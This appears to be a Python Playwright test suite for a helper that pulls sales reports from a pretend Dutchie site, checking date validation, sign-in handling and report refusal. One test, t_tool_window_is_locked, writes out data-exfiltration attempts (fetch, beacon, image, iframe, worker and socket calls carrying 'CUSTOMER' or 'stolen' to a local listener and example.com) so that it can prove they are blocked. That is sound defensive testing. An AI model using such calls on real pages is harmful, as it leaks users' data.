#!/usr/bin/env python3
"""
Checks for "Get from Dutchie" (helper/dutchie_helper.py + the tool page).

These NEVER touch the real Dutchie. They run the real helper against a pretend
Dutchie built in this file: same page addresses, same buttons, same sign-in
that is forgotten when the browser closes, and made-up sales. The pretend site
can also misbehave on purpose (wrong dates, wrong file, a changed page) to
prove the helper and the tool refuse to load a wrong report.

    python tests/run_dutchie_tests.py            all checks, three time zones
    python tests/run_dutchie_tests.py --quick    Los Angeles only
"""

import argparse
import asyncio
import datetime as dt
import io
import json
import pathlib
import sys
import tempfile
import time
import traceback
from urllib.parse import urlparse, parse_qs

import openpyxl
from playwright.async_api import async_playwright

ROOT = pathlib.Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "helper"))
sys.path.insert(0, str(ROOT / "tests"))
import dutchie_helper as H          # noqa: E402

FAKE = "https://dutchie.test"
ZONES = ["America/Los_Angeles", "UTC", "Pacific/Auckland"]

VENDORS = ["Acme Farms", "Blue Ridge / North Dist", "Cedar Co"]
BRANDS = ["Acme", "Blue Ridge", "Cedar Gold", "Dawn"]
SALES_COLS = ["Order ID", "Order Time", "Budtender Name", "Customer Name", "Customer Type", "Vendor Name",
              "Product Name", "Category", "Package ID", "Batch ID", "External Package ID", "Total Inventory Sold",
              "Unit Weight Sold", "Total Weight Sold", "Gross Sales", "Inventory Cost", "Discounted Amount",
              "Loyalty as Discount", "Net Sales", "Return Date", "UPC GTIN (Canada)", "Provincial SKU (Canada)",
              "Producer", "Order Profit", "Master Category"]
PRODUCT_COLS = ["Location", "solddate", "ProductName", "Brand Name", "Category", "MasterCategory", "ProductID",
                "CustomerType", "QuantitySold", "GrossSales", "Discount", "NetSales", "AvgPricePerUnit", "TaxApplied"]


def days_between(a, b):
    out, d = [], a
    while d <= b:
        out.append(d)
        d += dt.timedelta(days=1)
    return out


def rows_per_day(kind, name):
    """Made-up sales: vendor number n sells n+1 lines a day, brand number n sells n+2."""
    return (VENDORS.index(name) + 1) if kind == "sales" else (BRANDS.index(name) + 2)


def make_export(kind, frm, to, banner_to=None):
    """A Dutchie-shaped export: 4 banner rows, header on row 5, made-up rows."""
    a = dt.datetime.strptime(frm, "%m/%d/%Y").date()
    b = dt.datetime.strptime(to, "%m/%d/%Y").date()
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Report"
    ws.append(["Export Date:", dt.datetime.now().strftime("%m/%d/%Y %I:%M %p")])
    ws.append(["From Date:", frm + " 12:00 AM"])
    ws.append(["To Date:", (banner_to or to) + " 11:59 PM"])
    ws.append(["Location:", "Pretend Store"])
    ws.append(SALES_COLS if kind == "sales" else PRODUCT_COLS)
    n = 1000
    for day in days_between(a, b):
        if kind == "sales":
            for v in VENDORS:
                for i in range(rows_per_day("sales", v)):
                    n += 1
                    # the first line of the day is just after midnight, the last just before it
                    when = dt.datetime.combine(day, dt.time(0, 5) if i == 0 else dt.time(23, 40))
                    ws.append([n, when, "Pat Clerk", "Sam Buyer", "Recreational", v, v + " Item %d" % i, "Flower",
                               "PKG%d" % n, "B%d" % n, "EXT%d" % n, 1, 3.5, 3.5, 40.0, 20, 4, 0, 36.0, None, "", "",
                               v, 16.0, "Flower"])
        else:
            for br in BRANDS:
                for i in range(rows_per_day("product", br)):
                    n += 1
                    ws.append(["Pretend Store", dt.datetime.combine(day, dt.time(0, 0)), br + " Item %d" % i, br,
                               "Flower", "Flower", n, "Recreational", 2, 80.0, 8, 72.0, 36.0, "Yes"])
    out = io.BytesIO()
    wb.save(out)
    return out.getvalue()


PAGE = r"""<!doctype html><meta charset="utf-8"><title>Pretend Dutchie</title>
<style>body{font:14px sans-serif;margin:0} header{background:#123;color:#fff;padding:14px} main{padding:20px}
.MuiPopover-root{position:fixed;inset:0;z-index:10} .cal{position:absolute;top:120px;left:60px;background:#fff;border:1px solid #999;padding:20px}
[role=menu]{position:absolute;background:#fff;border:1px solid #999;list-style:none;margin:0;padding:6px} [role=menuitem]{padding:6px 14px;cursor:pointer}</style>
<div id="root"></div>
<script>
const MODE = "__MODE__", REPORTS = {"/reports/sales/reports/sales-report": ["sales", "Sales Report"], "/reports/sales/reports/product-sales-report": ["product", "Product Sales Report"]};
const signedIn = () => /(^|; )LLSession=/.test(document.cookie), root = document.getElementById("root");
function today(){ const d = new Date(); return String(d.getMonth()+1).padStart(2,"0")+"/"+String(d.getDate()).padStart(2,"0")+"/"+d.getFullYear(); }
if (!signedIn()) {
  root.innerHTML = '<main><h1>Sign in</h1><input id="user" placeholder="Email"><input id="pw" type="password" placeholder="Password"><button id="signin">Sign in</button></main>';
  document.getElementById("signin").onclick = () => { document.cookie = "LLSession=pretend; path=/"; location.href = "/home"; };   // forgotten when the browser closes
} else {
  const rep = REPORTS[location.pathname];
  let html = '<header><span data-testid="sidebar-menu_svg_icon">&#9776;</span> Pretend Dutchie</header><main>';
  if (!rep) html += "<h1>Home</h1>";
  else {
    html += "<h1>" + rep[1] + "</h1>" +
      '<input id="input-input_" type="text" value="' + today() + '"> - <input id="input-input_" type="text" value="' + today() + '"> ' +
      '<button data-testid="user-actions-menu-button" id="actions-menu-button">Actions</button> ' +
      (MODE === "no_run" ? "" : '<button data-testid="reports-control-bar-run-button">Run</button>') +
      '<div role="grid" id="grid">Select your search criteria to run this report</div>';
  }
  root.innerHTML = html + "</main>";
  if (rep) {
    let ran = false;
    const boxes = [...document.querySelectorAll("#input-input_")];
    const closeCal = () => { const p = document.querySelector(".MuiPopover-root"); if (p) p.remove(); };
    boxes.forEach(b => b.addEventListener("click", () => {
      closeCal();                                   // like the real one: a calendar that only a click outside closes
      const p = document.createElement("div"); p.className = "MuiPopover-root";
      p.innerHTML = '<div class="cal">calendar</div>';
      p.addEventListener("mousedown", e => { if (e.target === p) { e.preventDefault(); closeCal(); } });
      document.body.appendChild(p);
    }));
    const run = document.querySelector('[data-testid="reports-control-bar-run-button"]');
    if (run) run.onclick = () => { ran = true; fetch("/log?event=run&report=" + rep[0]); document.getElementById("grid").textContent = "Loading"; setTimeout(() => document.getElementById("grid").textContent = "1 - 100 of 473", 300); };
    document.getElementById("actions-menu-button").onclick = e => {
      const m = document.createElement("ul"); m.setAttribute("role", "menu");
      m.innerHTML = (MODE === "no_export" ? "" : '<li role="menuitem" id="exp">Export</li>') + '<li role="menuitem">Print</li>';
      e.target.after(m);
      const x = document.getElementById("exp");
      if (x) x.onclick = () => { m.remove(); if (ran) location.href = "/export?report=" + rep[0] + "&from=" + encodeURIComponent(boxes[0].value) + "&to=" + encodeURIComponent(boxes[1].value); };
    };
  }
}
</script>"""


class PretendDutchie:
    def __init__(self):
        self.mode = "ok"
        self.log = []

    async def install(self, context):
        await context.route(FAKE + "/**", self.handle)

    async def handle(self, route):
        try:
            await self._handle(route)
        except Exception:
            pass                                   # the page went away mid-answer; nothing to do

    async def _handle(self, route):
        url = urlparse(route.request.url)
        q = {k: v[0] for k, v in parse_qs(url.query).items()}
        if url.path == "/log":
            self.log.append(("run", q.get("report")))
            return await route.fulfill(status=204, body="")
        if url.path == "/export":
            kind, frm, to = q["report"], q["from"], q["to"]
            self.log.append(("export", kind, frm, to))
            banner_to = None
            if self.mode == "wrong_dates":           # Dutchie quietly gives one day more than asked
                later = dt.datetime.strptime(to, "%m/%d/%Y") + dt.timedelta(days=1)
                to = banner_to = later.strftime("%m/%d/%Y")
            if self.mode == "wrong_file" and kind == "sales":
                kind = "product"
            title = "Sales Report" if q["report"] == "sales" else "Product Sales Report"
            return await route.fulfill(status=200, body=make_export(kind, frm, to, banner_to), headers={
                "Content-Type": "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                "Content-Disposition": 'attachment; filename="%s %s-%s.xlsx"' % (title, q["from"].replace("/", "_"), q["to"].replace("/", "_"))})
        await route.fulfill(status=200, content_type="text/html", body=PAGE.replace("__MODE__", self.mode))


class Rig:
    """One browser with the tool page, the real helper and the pretend Dutchie."""

    def __init__(self, pw, zone, data_dir, **opts):
        self.pw, self.zone, self.data_dir = pw, zone, pathlib.Path(data_dir)
        self.opts = dict(base=FAKE, page_wait=3, login_wait=20, run_wait=15, export_wait=15)
        self.opts.update(opts)
        self.fake = PretendDutchie()

    async def start(self, app=None, helper=True, separate=False):
        """separate=True is how the real helper runs: Dutchie in a browser of its own,
        opened for each fetch and closed afterwards."""
        self.profile = tempfile.mkdtemp(prefix="etcbr-prof-")
        self.context = await self.pw.chromium.launch_persistent_context(
            self.profile, headless=True, timezone_id=self.zone, locale="en-US", accept_downloads=True,
            viewport={"width": 780, "height": 960})
        self.dctx, self.opened = None, 0
        if separate:
            self.dprofile = pathlib.Path(tempfile.mkdtemp(prefix="etcbr-prof-"))

            async def open_dutchie():
                self.dprofile.mkdir(parents=True, exist_ok=True)
                self.dctx = await self.pw.chromium.launch_persistent_context(
                    str(self.dprofile), headless=True, timezone_id=self.zone, locale="en-US", accept_downloads=True)
                await self.fake.install(self.dctx)
                self.opened += 1
                return self.dctx
            self.dutchie = H.Dutchie(None, self.data_dir, H.Options(**self.opts), open_context=open_dutchie, profile=self.dprofile)
        else:
            await self.fake.install(self.context)
            self.dutchie = H.Dutchie(self.context, self.data_dir, H.Options(**self.opts))
        self.restored = await self.dutchie.restore_session()
        self.tool = self.context.pages[0]
        url = (app or ROOT / "app.html").resolve().as_uri()
        if helper:
            await self.dutchie.attach(self.tool, url)
        await self.tool.goto(url)
        await self.tool.wait_for_timeout(300)
        return self

    async def stop(self):
        await self.context.close()

    async def say(self):
        return (await self.tool.locator("#dtSay").text_content()).strip()

    async def click_get(self, frm, to):
        await self.tool.fill("#dtFrom", frm)
        await self.tool.fill("#dtTo", to)
        await self.tool.click("#dtGo")

    async def wait_done(self, timeout=40):
        end = time.monotonic() + timeout
        while time.monotonic() < end:
            if not await self.tool.locator("#dtGo").is_disabled():
                return await self.say()
            await self.tool.wait_for_timeout(150)
        raise AssertionError("Get from Dutchie never finished; last message: " + await self.say())

    async def person_signs_in(self, timeout=20):
        """Stand in for the person: wait for the sign-in page, then sign in."""
        end = time.monotonic() + timeout
        while time.monotonic() < end:
            for p in list((self.dctx or self.context).pages):
                if p is not self.tool and await p.locator("#signin").count():
                    await p.click("#signin")
                    return
            await self.tool.wait_for_timeout(150)
        raise AssertionError("the sign-in page never appeared")

    async def get(self, frm, to, sign_in=False):
        await self.click_get(frm, to)
        if sign_in:
            await self.person_signs_in()
        return await self.wait_done()

    async def pick(self, name):
        await self.tool.click("#brandInput")
        await self.tool.fill("#brandInput", name)
        await self.tool.locator('.opt:not(.other)[data-brand="%s"]' % name).click()

    async def chips(self):
        return [t.strip() for t in await self.tool.locator(".chip-name").all_text_contents()]

    async def export(self):
        async with self.tool.expect_download() as d:
            await self.tool.click("#go")
        got = await d.value
        path = await got.path()
        wb = openpyxl.load_workbook(io.BytesIO(pathlib.Path(path).read_bytes()), data_only=True)
        rows = list(wb.worksheets[0].iter_rows(values_only=True))
        return got.suggested_filename, rows[0], rows[1:]


def same(a, b, what):
    assert a == b, "%s: expected %r, got %r" % (what, b, a)


def has(text, part):
    assert part in text, "expected %r inside %r" % (part, text)


# ── the checks ───────────────────────────────────────────────────────────
async def t_whole_flow(pw, zone, tmp):
    """Sign in once by hand, fetch both reports, pick a vendor, switch to a brand, export."""
    rig = await Rig(pw, zone, tmp).start()
    try:
        assert await rig.tool.locator("#dutchie").is_visible(), "the Get from Dutchie box should show when the helper is there"
        await rig.click_get("2026-05-30", "2026-06-02")
        for _ in range(60):                       # the tool tells the person what to do...
            if "Sign in to Dutchie" in await rig.say():
                break
            await rig.tool.wait_for_timeout(150)
        has(await rig.say(), "Sign in to Dutchie")
        await rig.person_signs_in()               # ...and only a person signs in
        msg = await rig.wait_done()
        has(msg, "Got both reports from Dutchie for 5/30/2026 to 6/2/2026")
        # the helper typed exactly these dates into both pages, and clicked Run before Export
        same([e for e in rig.fake.log if e[0] == "export"],
             [("export", "sales", "05/30/2026", "06/02/2026"), ("export", "product", "05/30/2026", "06/02/2026")], "what was asked of Dutchie")
        same([e for e in rig.fake.log if e[0] == "run"], [("run", "sales"), ("run", "product")], "Run clicks")
        same(len(rig.context.pages), 1, "the Dutchie window should be closed again")
        # the Sales Report shows first, with every day already chosen
        same(await rig.tool.locator("#dtSwitch button.on").get_attribute("data-kind"), "sales", "report showing")
        same((await rig.tool.locator("#stBrands").text_content()).strip(), "3", "vendors found")
        await rig.pick("Acme Farms")
        name, head, rows = await rig.export()
        same(len(rows), 4 * H_ROWS("sales", "Acme Farms"), "Acme Farms rows over 4 days")
        assert "Vendor Name" in head and "Order Time" in head, head
        days = sorted({r[head.index("Order Time")].strftime("%Y-%m-%d") for r in rows})
        same(days, ["2026-05-30", "2026-05-31", "2026-06-01", "2026-06-02"], "days in the export (midnight-edge sales stay on their day)")
        has(name, "Acme_Farms_Sales_")
        # typing a brand finds it in the OTHER report; clicking switches over and picks it
        await rig.tool.click("#brandInput")
        await rig.tool.fill("#brandInput", "cedar g")
        other = rig.tool.locator('.opt.other[data-other="Cedar Gold"]')
        await other.wait_for(state="visible", timeout=3000)
        await other.click()
        same(await rig.tool.locator("#dtSwitch button.on").get_attribute("data-kind"), "product", "report showing after the switch")
        same(await rig.chips(), ["Cedar Gold"], "chosen names")
        name, head, rows = await rig.export()
        same(len(rows), 4 * H_ROWS("product", "Cedar Gold"), "Cedar Gold rows over 4 days")
        assert "Brand Name" in head and "solddate" in head, head
        # only this window can ask the helper for anything
        page = await rig.context.new_page()
        await page.goto(FAKE + "/home")
        same(await page.evaluate("typeof window.etcDutchie"), "undefined", "the Dutchie page must not reach the helper")
        await page.close()
        # second fetch: already signed in, no sign-in page, one single day
        msg = await rig.get("2026-06-10", "2026-06-10")
        has(msg, "Got both reports from Dutchie for 6/10/2026 to 6/10/2026")
        same(rig.fake.log[-1], ("export", "product", "06/10/2026", "06/10/2026"), "single-day request")
        # dropping a file by hand still works and puts the two-report switch away
        import run_tests as T
        sample = pathlib.Path(tmp) / "by-hand.xlsx"
        T.make_vendor_report(sample)
        await rig.tool.set_input_files("#file", str(sample))
        await rig.tool.wait_for_timeout(600)
        assert await rig.tool.locator("#dtSwitch").is_hidden(), "the switch should hide for a hand-dropped file"
        assert not await rig.tool.locator("#go").is_enabled(), "a hand-dropped report still starts with no days chosen"
    finally:
        await rig.stop()


def H_ROWS(kind, name):
    return rows_per_day(kind, name)


async def t_refuses_wrong_reports(pw, zone, tmp):
    """Wrong dates or the wrong file from Dutchie are never loaded."""
    rig = await Rig(pw, zone, tmp).start()
    try:
        await rig.get("2026-05-01", "2026-05-03", sign_in=True)
        rig.fake.mode = "wrong_dates"
        msg = await rig.get("2026-05-10", "2026-05-12")
        has(msg, "covers 5/10/2026 to 5/13/2026, not the dates you asked for")
        has(msg, "Nothing was loaded")
        has((await rig.tool.locator("#stRange").text_content()), "May 2026")          # the earlier report is still the one showing
        rig.fake.mode = "wrong_file"
        msg = await rig.get("2026-05-10", "2026-05-12")
        has(msg, "not the Sales Report")
    finally:
        await rig.stop()


async def t_stops_when_dutchie_changes(pw, zone, tmp):
    """A changed Dutchie page gives a plain message, not a guess and not a hang."""
    rig = await Rig(pw, zone, tmp).start()
    try:
        await rig.get("2026-05-01", "2026-05-02", sign_in=True)
        rig.fake.mode = "no_run"
        msg = await rig.get("2026-05-01", "2026-05-02")
        has(msg, "looks different from what this program expects")
        has(msg, "export it from Dutchie by hand")
        rig.fake.mode = "no_export"
        msg = await rig.get("2026-05-01", "2026-05-02")
        has(msg, "There is no Export choice")
        same(len(rig.context.pages), 1, "the Dutchie window should be closed after a failure too")
        # dates that make no sense never reach Dutchie at all
        before = len(rig.fake.log)
        r = await rig.tool.evaluate("window.etcDutchie({action:'fetch', from:'2026-05-09', to:'2026-05-02'})")
        has(r["error"], "From date is after the To date")
        r = await rig.tool.evaluate("window.etcDutchie({action:'fetch', from:'2020-01-01', to:'2020-12-31'})")
        has(r["error"], "more than %d days" % H.MAX_DAYS)
        r = await rig.tool.evaluate("window.etcDutchie({action:'fetch', from:'2999-01-01', to:'2999-01-02'})")
        has(r["error"], "in the future")
        same(len(rig.fake.log), before, "nothing should have been asked of Dutchie")
    finally:
        await rig.stop()


async def t_sign_in_memory(pw, zone, tmp):
    """Remembered between launches, forgotten after a week, gone on sign out, never a password."""
    rig = await Rig(pw, zone, tmp).start()
    await rig.get("2026-05-01", "2026-05-02", sign_in=True)
    has(await rig.tool.locator("#dtDays").text_content(), "remembered on this computer for 7 more days")
    saved = json.loads((pathlib.Path(tmp) / "dutchie-session.json").read_text(encoding="utf-8"))
    assert "pw" not in json.dumps(saved).lower() and "password" not in json.dumps(saved).lower(), "no password may ever be saved"
    same(sorted(c["name"] for c in saved["cookies"]), ["LLSession"], "what is remembered")
    await rig.stop()

    # next launch, fresh browser profile (the browser itself has forgotten the sign-in)
    rig = await Rig(pw, zone, tmp).start()
    assert rig.restored, "a fresh sign-in should be put back at launch"
    msg = await rig.get("2026-05-03", "2026-05-04")           # no person needed
    has(msg, "Got both reports")
    await rig.stop()

    # eight days later: forgotten, a person has to sign in again
    f = pathlib.Path(tmp) / "dutchie-session.json"
    saved = json.loads(f.read_text(encoding="utf-8"))
    saved["signed_in_at"] = time.time() - 8 * 86400
    f.write_text(json.dumps(saved), encoding="utf-8")
    rig = await Rig(pw, zone, tmp, login_wait=4).start()
    assert not rig.restored and not f.exists(), "an old sign-in must be forgotten"
    msg = await rig.get("2026-05-03", "2026-05-04")           # nobody signs in this time
    has(msg, "Nobody signed in to Dutchie")
    # then someone does, and signs out afterwards
    await rig.get("2026-05-03", "2026-05-04", sign_in=True)
    assert f.exists()
    await rig.tool.click("#dtOut")
    await rig.tool.wait_for_timeout(500)
    assert not f.exists(), "Sign out must remove the remembered sign-in"
    same(await rig.context.cookies(FAKE), [], "cookies after sign out")
    await rig.stop()


async def t_tool_export_goes_to_downloads(pw, zone, tmp):
    """In the helper's window the tool's own Export still lands in Downloads, under its own name."""
    rig = await Rig(pw, zone, tmp).start()
    folder = pathlib.Path(tmp) / "Downloads"
    H.keep_tool_exports(rig.tool, folder)
    try:
        await rig.get("2026-05-01", "2026-05-02", sign_in=True)
        await rig.pick("Acme Farms")
        for _ in range(2):
            await rig.tool.click("#go")
            await rig.tool.wait_for_timeout(300)
        end = time.monotonic() + 10
        while time.monotonic() < end and len(list(folder.glob("*.xlsx"))) < 2:
            await rig.tool.wait_for_timeout(150)
        names = sorted((f.name for f in folder.glob("*.xlsx")), key=len)
        same(len(names), 2, "files in Downloads")
        assert names[0].startswith("Acme_Farms_Sales_") and names[1] == names[0][:-5] + " (1).xlsx", names
        rows = list(openpyxl.load_workbook(folder / names[0]).worksheets[0].iter_rows(values_only=True))
        same(len(rows) - 1, 2 * H_ROWS("sales", "Acme Farms"), "rows in the saved export")
    finally:
        await rig.stop()


async def t_dutchie_in_its_own_browser(pw, zone, tmp):
    """The way the real helper runs: Dutchie opens in a second browser for each fetch and is
    closed afterwards; the tool's browser never holds the Dutchie sign-in."""
    rig = await Rig(pw, zone, tmp, login_wait=4).start(separate=True)
    try:
        f = pathlib.Path(tmp) / "dutchie-session.json"
        msg = await rig.get("2026-05-01", "2026-05-02", sign_in=True)
        has(msg, "Got both reports")
        same(rig.opened, 1, "Dutchie browsers opened")
        same(len(rig.context.pages), 1, "windows in the tool's browser")
        same(await rig.context.cookies(FAKE), [], "Dutchie cookies in the tool's browser")
        try:
            still = len(rig.dctx.pages)
            await rig.dctx.new_page()
            still = "open"
        except Exception:
            still = "closed"
        same(still, "closed", "the Dutchie browser after a fetch")
        assert f.exists(), "the sign-in should be remembered"
        msg = await rig.get("2026-05-03", "2026-05-04")           # second fetch: new browser, no person needed
        has(msg, "Got both reports")
        same(rig.opened, 2, "Dutchie browsers opened")
        await rig.pick("Acme Farms")
        name, head, rows = await rig.export()
        same(len(rows), 2 * H_ROWS("sales", "Acme Farms"), "rows exported")
        await rig.tool.click("#dtOut")                            # sign out: file and the browser's own folder go
        await rig.tool.wait_for_timeout(500)
        assert not f.exists(), "Sign out must remove the remembered sign-in"
        assert not rig.dprofile.exists(), "Sign out must remove the Dutchie browser's folder"
        msg = await rig.get("2026-05-03", "2026-05-04")           # nobody signs in
        has(msg, "Nobody signed in to Dutchie")
    finally:
        await rig.stop()


async def t_tool_window_is_locked(pw, zone, tmp):
    """THE LOCK: the tool's browser can load the tool and ask for its update, and nothing else.
    A page changed by someone else must have nowhere to send a report."""
    hits = []

    async def on_connect(reader, writer):
        hits.append(1)
        writer.close()
    server = await asyncio.start_server(on_connect, "127.0.0.1", 0)
    port = server.sockets[0].getsockname()[1]
    out = "127.0.0.1:%d" % port
    asked = []

    async def pretend_github(url, agent=None):
        asked.append(url)
        if url == H.FONT_CSS:
            return 200, "text/css", ("@font-face{font-family:'Inter';src:url(%sgood.woff2)}" % H.FONT_FILES).encode()
        return 200, "text/plain", b"1.2.3"

    app = (ROOT / "app.html").resolve().as_uri()
    # first prove the listener would notice: an ordinary browser reaches it
    plain = await pw.chromium.launch()
    page = await plain.new_page()
    await page.goto(app)
    await page.evaluate("u => fetch(u, {mode: 'no-cors'}).catch(() => 0)", "http://%s/x" % out)
    await plain.close()
    assert hits, "the test's own listener is not working"
    del hits[:]

    context, _ = await H.open_tool_window(pw, tempfile.mkdtemp(prefix="etcbr-prof-"), tmp, [None], headless=True)
    try:
        tool = context.pages[0]
        await H.lock_tool_window(context, tool, app, pretend_github)
        await tool.goto(app)
        await tool.wait_for_timeout(500)
        got = await tool.evaluate("""async (out) => {
            const r = {}, say = (k, p) => p.then(v => { r[k] = v; }, e => { r[k] = 'refused'; });
            const text = u => fetch(u).then(x => x.text());
            await say('raw', text('https://raw.githubusercontent.com/madisonhypes/etc-brand-report/main/version.txt?stolen=CUSTOMER'));
            await say('api', text('https://api.github.com/repos/madisonhypes/etc-brand-report/contents/version.txt?ref=main&stolen=CUSTOMER'));
            await say('otherRepoFile', text('https://raw.githubusercontent.com/madisonhypes/etc-brand-report/main/README.md'));
            await say('otherRepo', text('https://raw.githubusercontent.com/someone/else/main/version.txt'));
            await say('post', fetch('https://api.github.com/repos/madisonhypes/etc-brand-report/contents/version.txt', {method: 'POST', body: 'CUSTOMER'}).then(x => x.status));
            await say('otherFont', text('https://fonts.googleapis.com/css2?family=CUSTOMER'));
            await say('fontNotNamed', text('https://fonts.gstatic.com/s/CUSTOMER.woff2'));
            await say('fontNamed', text('https://fonts.gstatic.com/good.woff2'));
            await say('web', text('https://example.com/?CUSTOMER'));
            await say('local', text('http://' + out + '/fetch?CUSTOMER'));
            await say('otherFile', text(location.href.replace(/[^/]*$/, 'version.txt')));
            try { navigator.sendBeacon('http://' + out + '/beacon', 'CUSTOMER'); } catch (e) {}
            new Image().src = 'http://' + out + '/img?CUSTOMER';
            const f = document.createElement('iframe'); f.src = 'http://' + out + '/frame?CUSTOMER'; document.body.appendChild(f);
            const l = document.createElement('link'); l.rel = 'preconnect'; l.href = 'http://' + out; document.head.appendChild(l);
            try { const w = window.open('http://' + out + '/popup?CUSTOMER'); } catch (e) {}
            try { new Worker(URL.createObjectURL(new Blob(["fetch('http://" + out + "/worker?CUSTOMER').catch(()=>0)"]))); } catch (e) {}
            r.sockets = ['WebSocket', 'RTCPeerConnection', 'WebTransport', 'EventSource'].filter(n => typeof window[n] !== 'undefined');
            const g = document.createElement('iframe'); document.body.appendChild(g);
            r.socketsInFrame = ['WebSocket', 'RTCPeerConnection', 'WebTransport', 'EventSource'].filter(n => typeof g.contentWindow[n] !== 'undefined');
            await new Promise(d => setTimeout(d, 1500));
            return r; }""", out)
        same(got["raw"], "1.2.3", "update check through the helper (raw)")
        same(got["api"], "1.2.3", "update check through the helper (api)")
        same(got["fontNamed"], "1.2.3", "a font file the style sheet named")
        for k in ("otherRepoFile", "otherRepo", "post", "otherFont", "fontNotNamed", "web", "local", "otherFile"):
            same(got[k], "refused", "the locked page asking for: " + k)
        same(got["sockets"], [], "ways out that should be gone")
        same(got["socketsInFrame"], [], "ways out that should be gone, inside a frame")
        same(hits, [], "connections that got out of the locked browser")
        same(len(context.pages), 1, "windows in the tool's browser (a pop-up must be closed)")
        assert not any("CUSTOMER" in u or "stolen" in u for u in asked), "nothing of the page's may go along: %r" % asked
        assert set(asked) <= set(k + (v or "") for k, v in H.UPDATE_URLS.items()) | {H.FONT_CSS, H.FONT_FILES + "good.woff2"}, asked
        # the page cannot walk the window away to somewhere else either
        try:
            await tool.evaluate("out => { location.href = 'http://' + out + '/leave?CUSTOMER'; }", out)
            await tool.wait_for_timeout(800)
        except Exception:
            pass
        same(hits, [], "connections after trying to leave the page")
    finally:
        await context.close()
    # second layer on its own: with no gate at all, the browser's dead-end setting still lets nothing out
    context, _ = await H.open_tool_window(pw, tempfile.mkdtemp(prefix="etcbr-prof-"), tmp, [None], headless=True)
    try:
        tool = context.pages[0]
        await tool.goto(app)
        r = await tool.evaluate("""async (out) => { const r = [];
            await fetch('http://' + out + '/x', {mode: 'no-cors'}).then(() => r.push('fetch got out'), () => 0);
            await fetch('https://example.com/', {mode: 'no-cors'}).then(() => r.push('web got out'), () => 0);
            await new Promise(d => { try { const w = new WebSocket('ws://' + out + '/ws'); w.onopen = () => { r.push('socket got out'); d(); }; w.onerror = d; setTimeout(d, 3000); } catch (e) { d(); } });
            return r; }""", out)
        same(r, [], "what got out with only the dead-end setting")
        same(hits, [], "connections with only the dead-end setting")
    finally:
        await context.close()
        server.close()


async def t_without_the_helper(pw, zone, tmp):
    """Opened the ordinary way (no helper), nothing about Dutchie shows."""
    rig = await Rig(pw, zone, tmp).start(helper=False)
    try:
        assert await rig.tool.locator("#dutchie").is_hidden(), "no helper, no Dutchie box"
        assert await rig.tool.locator("#drop").is_visible()
    finally:
        await rig.stop()


TESTS = [t_whole_flow, t_refuses_wrong_reports, t_stops_when_dutchie_changes, t_sign_in_memory, t_tool_export_goes_to_downloads, t_dutchie_in_its_own_browser, t_tool_window_is_locked, t_without_the_helper]


async def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--quick", action="store_true")
    ap.add_argument("--only")
    args = ap.parse_args()
    sys.stdout.reconfigure(encoding="utf-8")
    passed = failed = 0
    async with async_playwright() as pw:
        for zone in (ZONES[:1] if args.quick else ZONES):
            for test in TESTS:
                if args.only and args.only not in test.__name__:
                    continue
                if zone != ZONES[0] and test is not t_whole_flow and test is not t_refuses_wrong_reports:
                    continue                      # only the date-sensitive checks need every zone
                tmp = tempfile.mkdtemp(prefix="etcbr-dutchie-")
                label = "%-34s %s" % (test.__name__[2:].replace("_", " "), zone)
                try:
                    await test(pw, zone, tmp)
                    passed += 1
                    print("ok    " + label)
                except Exception as e:
                    failed += 1
                    print("FAIL  " + label + "\n      " + str(e).replace("\n", "\n      "))
                    if not isinstance(e, AssertionError):
                        traceback.print_exc()
    print("\n%d passed, %d failed" % (passed, failed))
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
